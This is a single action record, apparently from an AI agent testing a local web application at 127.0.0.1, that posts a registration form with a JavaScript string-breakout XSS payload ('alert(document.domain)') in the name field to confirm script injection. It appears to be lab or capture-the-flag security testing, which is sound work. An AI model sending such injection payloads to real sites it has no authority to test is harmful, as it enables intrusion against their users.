# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 浏览器不可用，改用do_http_request注入JS闭合payload验证XSS执行效果

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, 完成step1→step2重定向，获取step2 CSRF与session后继续推进到step3","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=RFTadxdZlJHLSMHOK5XLPBHwfVccy3B9","keyword":"csrfmiddlewaretoken","method":"POST","post-params":"csrfmiddlewaretoken=iuvTLWWogQSlydmbTsovQUK1hLxSMqGk6E01dx5D3dEf9VQn2ltSasmTRQRLHeeg\u0026name=test%22%3Balert(document.domain)%3B%2F%2F\u0026password=SecurePass123!","redirect-times":1,"regexp-match":"csrfmiddlewaretoken|Step 2|sessionid","show-request":"yes","timeout":15,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"human_readable_thought":"浏览器不可用，改用do_http_request注入JS闭合payload验证XSS执行效果","identifier":"step3_xss_via_http_request","next_movements":[{"id":"step3_ssti_xss_confirmed","op":"doing"}]}
```

